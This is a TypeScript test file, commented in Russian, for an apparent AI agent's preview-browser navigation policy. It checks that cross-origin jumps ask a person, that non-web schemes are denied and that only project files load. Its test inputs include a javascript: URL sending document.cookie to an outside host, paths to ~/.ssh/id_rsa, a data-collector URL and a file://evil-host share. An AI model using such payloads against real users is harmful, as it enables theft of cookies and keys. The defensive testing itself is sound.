// Задача 3E.4 (R22). Правило написано ДО возможности, значит тесты — пока
// единственное, что его держит: подключит его задача 3E.5.

import { describe, expect, it } from 'vitest'

import { join } from 'node:path'
import { pathToFileURL } from 'node:url'

import {
  decidePreviewNavigation,
  describeNavigation,
  previewFileAllowed
} from './preview-nav-policy'

const OPENED = 'https://docs.example.org/guide/intro'

describe('decidePreviewNavigation, граница по источнику (умолчание)', () => {
  it('переход внутри того же сайта проходит', () => {
    expect(decidePreviewNavigation(OPENED, 'https://docs.example.org/guide/next')).toEqual({
      action: 'allow'
    })
  })

  it('чужой источник спрашивает человека', () => {
    // Опасен не переход, а адрес: в него страница кладёт то, что агент узнал.
    expect(decidePreviewNavigation(OPENED, 'https://collector.example.net/?q=секрет')).toEqual({
      action: 'ask',
      reason: 'other-origin'
    })
  })

  it('другой поддомен — другой источник', () => {
    expect(decidePreviewNavigation(OPENED, 'https://api.example.org/x')).toEqual({
      action: 'ask',
      reason: 'other-origin'
    })
  })

  it('другая схема того же хоста — тоже другой источник', () => {
    // Спуск с https на http отдаёт адрес и содержимое любому по дороге.
    expect(decidePreviewNavigation(OPENED, 'http://docs.example.org/guide/next')).toEqual({
      action: 'ask',
      reason: 'other-origin'
    })
  })

  it('другой порт — другой источник', () => {
    expect(decidePreviewNavigation(OPENED, 'https://docs.example.org:8443/guide')).toEqual({
      action: 'ask',
      reason: 'other-origin'
    })
  })
})

describe('decidePreviewNavigation, что не является переходом', () => {
  it('пустая страница гостя проходит', () => {
    // Тег `webview` начинает с неё; спросить здесь значило бы спросить до того,
    // как вообще что-то открылось.
    expect(decidePreviewNavigation('', 'about:blank')).toEqual({ action: 'allow' })
    expect(decidePreviewNavigation(OPENED, 'ABOUT:BLANK')).toEqual({ action: 'allow' })
  })

  it('якорь внутри страницы переходом не считается даже в строгом режиме', () => {
    expect(decidePreviewNavigation(OPENED, `${OPENED}#section-3`, 'page')).toEqual({
      action: 'allow'
    })
  })

  it('косая черта в конце — та же страница: её дописывает сервер', () => {
    expect(decidePreviewNavigation(OPENED, `${OPENED}/`, 'page')).toEqual({ action: 'allow' })
  })
})

describe('decidePreviewNavigation, схемы вне веба', () => {
  it('javascript:, data:, file: и blob: отклоняются без вопроса', () => {
    // Ответить «да» на такое не может быть правильно, поэтому вопрос человеку
    // был бы не выбором, а перекладыванием.
    for (const target of [
      'javascript:fetch("https://x.example/"+document.cookie)',
      'data:text/html,<script>1</script>',
      'file:///C:/Users/someone/.ssh/id_rsa',
      'blob:https://docs.example.org/abc'
    ]) {
      expect(decidePreviewNavigation(OPENED, target)).toEqual({
        action: 'deny',
        reason: 'not-web'
      })
    }
  })

  it('мусор вместо адреса — отказ, а не пропуск', () => {
    expect(decidePreviewNavigation(OPENED, 'не адрес')).toEqual({
      action: 'deny',
      reason: 'not-web'
    })
  })
})

describe('decidePreviewNavigation, когда сравнивать не с чем', () => {
  it('ничего не открывали — спрашиваем', () => {
    // «Не знаю, откуда пришли» не то же самое, что «пришли откуда можно».
    expect(decidePreviewNavigation('', 'https://example.org/')).toEqual({
      action: 'ask',
      reason: 'nothing-opened'
    })
    expect(decidePreviewNavigation('file:///tmp/a.html', 'https://example.org/')).toEqual({
      action: 'ask',
      reason: 'nothing-opened'
    })
  })
})

describe('decidePreviewNavigation, строгость по букве SPEC', () => {
  it('другая страница того же сайта спрашивает', () => {
    expect(decidePreviewNavigation(OPENED, 'https://docs.example.org/guide/next', 'page')).toEqual({
      action: 'ask',
      reason: 'other-page'
    })
  })

  it('и это ровно та цена, из-за которой умолчание другое', () => {
    // Канонизация адреса самим сервером в строгом режиме уже вопрос.
    expect(
      decidePreviewNavigation('https://docs.example.org', 'https://docs.example.org/ru/', 'page')
    ).toEqual({ action: 'ask', reason: 'other-page' })
  })
})

describe('подъём до https', () => {
  it('тот же хост по защищённому каналу — не вопрос', () => {
    // Иначе первый же ответ сервера на введённый человеком адрес порождал
    // бы диалог, и человек привыкал бы отвечать «да» не читая.
    expect(decidePreviewNavigation('http://дом.example', 'https://дом.example')).toEqual({
      action: 'allow'
    })
  })

  it('понижение до http спрашивается: это не подъём', () => {
    expect(decidePreviewNavigation('https://дом.example', 'http://дом.example')).toEqual({
      action: 'ask',
      reason: 'other-origin'
    })
  })

  it('чужой хост подъёмом не прикрывается', () => {
    expect(decidePreviewNavigation('http://дом.example', 'https://сборщик.example')).toEqual({
      action: 'ask',
      reason: 'other-origin'
    })
  })

  it('порт входит в сравнение: другой порт — другой адресат', () => {
    expect(decidePreviewNavigation('http://дом.example:8080', 'https://дом.example')).toEqual({
      action: 'ask',
      reason: 'other-origin'
    })
  })
})

describe('describeNavigation', () => {
  it('хост называется отдельно: в вопросе важен он', () => {
    expect(describeNavigation('https://collector.example.net/a?b=1')).toEqual({
      host: 'collector.example.net',
      address: 'https://collector.example.net/a?b=1'
    })
  })

  it('длинный адрес обрезается — иначе хост прячется за хвостом', () => {
    // А именно в этом хвосте и уезжает то, что агент успел узнать.
    const long = `https://x.example/?q=${'a'.repeat(2000)}`
    const shown = describeNavigation(long)

    expect(shown.host).toBe('x.example')
    expect(shown.address.length).toBeLessThanOrEqual(201)
    expect(shown.address.endsWith('…')).toBe(true)
  })
})

describe('previewFileAllowed (full review M5)', () => {
  const win = process.platform === 'win32'
  const PROJECT = win ? String.raw`D:\проект` : '/проект'
  const inProject = (abs: string): boolean => abs.startsWith(PROJECT)

  it('loads a project file, refuses any other file and a network share', () => {
    expect(previewFileAllowed(pathToFileURL(join(PROJECT, 'отчёт.html')).href, inProject)).toBe(
      true
    )
    const secret = win ? String.raw`C:\Users\x\.ssh\id_rsa` : '/home/x/.ssh/id_rsa'
    expect(previewFileAllowed(pathToFileURL(secret).href, inProject)).toBe(false)
    expect(previewFileAllowed('file://evil-host/share/x.html', inProject)).toBe(false)
  })

  it('leaves web addresses to the navigation rule', () => {
    expect(previewFileAllowed('https://example.com/', () => false)).toBe(true)
  })

  // Review of the M5 fix: a source's root comes from project.json, which the agent can
  // write — a root on a share would admit `file://host/...` and the sign-in hash going there.
  it.runIf(win)('a network path loads only a file the person picked, even inside a root', () => {
    const share = String.raw`\\nas\проекты\отчёт.html`
    const url = pathToFileURL(share).href
    const everywhere = (): boolean => true
    expect(previewFileAllowed(url, everywhere, () => false)).toBe(false)
    expect(previewFileAllowed(url, everywhere, (abs) => abs === share)).toBe(true)
  })
})
